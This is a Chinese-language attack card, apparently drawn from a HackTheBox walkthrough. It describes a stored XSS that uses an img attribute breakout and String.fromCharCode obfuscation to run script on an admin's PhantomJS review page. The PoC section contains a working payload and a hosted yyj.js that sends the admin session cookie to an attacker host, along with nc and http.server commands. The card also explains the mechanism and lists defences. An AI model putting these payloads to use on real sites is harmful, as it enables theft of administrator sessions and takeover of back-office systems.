---
id: web-generic-xss-admin-review-img-attr-breakout-charcode
title: 存储型 XSS 绕过 HTML 实体编码：img 属性逃逸 + String.fromCharCode 编码内联脚本，在管理员 PhantomJS 审核页窃取会话 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: xss-entity-encoding-bypass-attribute-breakout-charcode
aliases:
- 备注审核存储型 XSS
- img src 属性逃逸 XSS
- String.fromCharCode 混淆 XSS
- PhantomJS 管理员 Cookie 窃取
tags:
- xss
- stored-xss
- filter-bypass
- attribute-breakout
- charcode-obfuscation
- admin-bot
- phantomjs
- cookie-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V734
  verified_at: '2026-11-14T06:33:49+08:00'
  notes: 已对照 11907 原文与 15 张图片核对：备注审核提示（1 分钟内）、<script src> 被编码为 &lt;/&gt;、img src 属性逃逸 + String.fromCharCode 载荷、yyj.js 读取 getElementsByName("cookie") 外带、PhantomJS/2.1.1 回连与 Referer localhost:8000/vac/<uuid> 均与原文/截图一致（截图 06 试探载荷为 /xss，正文文字为 /xsstest，卡按正文引用）。原文为 HTB 靶机 walkthrough，无组件受影响版本与 CVE，未设 affected_versions。未验证点：未实际复现 PhantomJS 审核渲染路径。
---

## 一句话结论

用户备注被存储后交给管理员审核，直接提交 `<script src=...>` 会在备注展示处被 HTML 实体编码而失效；改用 `<img src="x/>` 终止原标签、再接 `<script>eval(String.fromCharCode(...))</script>` 的载荷，让内联脚本用纯数字字符码在运行时拼出外链脚本地址，最终在管理员的 PhantomJS 审核页面执行攻击者 JS、读取页面内会话 Cookie 并外带，从而接管后台。

## 原理

- **属性逃逸**：payload 从 `img` 的 `src` 属性值内部开始，未被转义的双引号 `"` 闭合属性值，`/>` 结束 `<img>` 标签；浏览器容错解析会把其后的 `<script>` 当作新的独立元素执行。只对整段输入做「是否包含危险标签」判断或只在部分上下文中转义尖括号的过滤写法，会漏掉这种把标签从属性内“挤”出来的拼接形态。
- **字符码汇编**：`eval(String.fromCharCode(...))` 的源码里只有数字和逗号，不出现 `<script`、`document.write`、`src`、攻击者域名等任何关键字；即便过滤器按关键字黑名单匹配，运行时 `String.fromCharCode` 仍会还原出完整脚本字符串并交给 `eval` 执行。原文中内层字符串为 `document.write('<script src="http://10.10.14.2/yyj.js"></script>')`，由脚本预先生成整串字符码。
- **审核态渲染差异**：原文实测同一备注在用户视图里被实体编码（`<`/`>` 变成 `&lt;`/`&gt;`，页面上再显示为 `&amp;lt;`），但在管理员 PhantomJS 审核页 `/vac/<uuid>` 中该 payload 被执行——回连请求的 Referer 为 `http://localhost:8000/vac/8dd841ff-...`，证明用户展示路径与审核/后台渲染路径的转义不一致。存储型 XSS 打管理员的关键就在找到这类“用户视图安全、审核视图不设防”的入口；原文未披露服务端过滤的具体实现，img 变体为何能在编码后仍生效属原文实测结果，机制细节未验证。
- **凭据就在页面内**：管理员审核页把会话 Cookie 放在名为 `cookie` 的表单元素里（payload 读取 `document.getElementsByName("cookie")[0].value`），连 `document.cookie` 都不需要；若 Cookie 为 HttpOnly，此路径失效，需要改为在页面上下文里直接调用后台接口（CSRF/接口滥用）。

## 触发条件

- 存在用户可控内容被持久化存储，并在管理员/审核机器人上下文中渲染（备注审核页、通知预览、后台列表等）。
- 渲染路径的过滤/转义不一致，或黑名单可用属性逃逸、编码混淆绕过。
- 审核方会执行 JavaScript（原文为 PhantomJS 2.1.1 headless 浏览器）。
- 管理员会话凭据可被页面内 JS 读取（非 HttpOnly，或页面自带保存 Cookie 的隐藏元素）。

## 利用步骤

1. 在备注/留言处提交 `<script src='http://attack/xsstest'></script>` 试探：观察展示端是否把 `<`/`>` 实体编码、本地是否收到回连。
2. 构造属性逃逸 + 字符码 payload 重新提交，内层 JS 用 `document.write` 写入外链脚本。
3. 攻击机用 `python -m http.server 80` 托管 `yyj.js`，另起 `nc -lnvp 81` 接收外带。
4. 等待审核机器人访问备注（原文提示审核在 1 分钟内完成，实际由 PhantomJS 从 `localhost:8000` 打开 `/vac/<uuid>`）。
5. `yyj.js` 在 `DOMContentLoaded` 后读取名为 `cookie` 的元素值，`location` 跳到攻击机 81 端口带出；抓包获得管理员会话 Cookie。
6. 使用该 Cookie 访问 `/admin` 等后台接口，完成权限提升。

## PoC

```python
payload = '''document.write('<script src="http://10.10.14.2/yyj.js"></script>');'''
print(','.join(str(ord(c)) for c in payload))
# 100,111,99,... 把输出填进下面的 CHARCODES
```

```html
<img src="x/><script>eval(String.fromCharCode(CHARCODES));</script>">
```

托管的 `yyj.js`：

```js
window.addEventListener('DOMContentLoaded', function () {
  window.location = "http://10.10.14.2:81/?cookie=" +
    encodeURI(document.getElementsByName("cookie")[0].value);
});
```

回连特征（管理员机器人访问审核页时触发）：

```
GET /yyj.js HTTP/1.1
Referer: http://localhost:8000/vac/8dd841ff-3f44-4f2b-9324-9a833e2c6b65
User-Agent: ... PhantomJS/2.1.1 Safari/538.1
```

## 变体与关联

- 内层脚本可不经 `document.write`，直接用 `eval` 执行 `fetch`/`XMLHttpRequest`/`new Image().src` 外带，或读取页面表单与 DOM 业务数据。
- 字符码混淆可换成 `atob('...')`、`unescape('%xx')`、模板字符串拼接、`[].constructor.constructor('...')()` 等构造方式；属性逃逸可换成 `" onmouseover="...` 等无尖括号事件处理器（见关联卡）。
- 审核机器人若是真实浏览器会话，可进一步打 XS-Leak、CSRF 或后台存储型 SXSS；Cookie HttpOnly 时转向接口滥用。
- 关联：[[web-generic-xss-filter-bypass-encoding-obfuscation]]（黑名单/编码绕过总览）、[[web-generic-xss-blacklist-attr-breakout-onmouseover-dom-exfil]]（属性逃逸 + 无尖括号事件处理器）、[[web-generic-xss-admin-blind-stored-registration]]（打管理员的盲存储型 XSS）。

## 检测与防御

- 输出编码必须按上下文进行（HTML 正文、属性、JS、URL 分别编码），不要用黑名单或只编码尖括号；模板引擎默认转义不要随意关闭。
- 审核后台、邮件预览、通知列表与用户视图共用同一套转义/sanitize 逻辑（如 DOMPurify），避免“前台安全、后台不设防”。
- 会话 Cookie 设置 HttpOnly + Secure + SameSite；后台关键操作加 CSRF Token。
- 部署 CSP：禁止内联脚本（`script-src` 无 `unsafe-inline`）、限制 `connect-src`/`img-src`/`frame-src` 出站域，可显著提高字符码执行后的外带难度。
- 审核/爬虫机器人出站加白名单与网络隔离，浏览器沙箱内不携带高权限会话；对提交内容做存储时的服务端清洗与长度/字符审计。
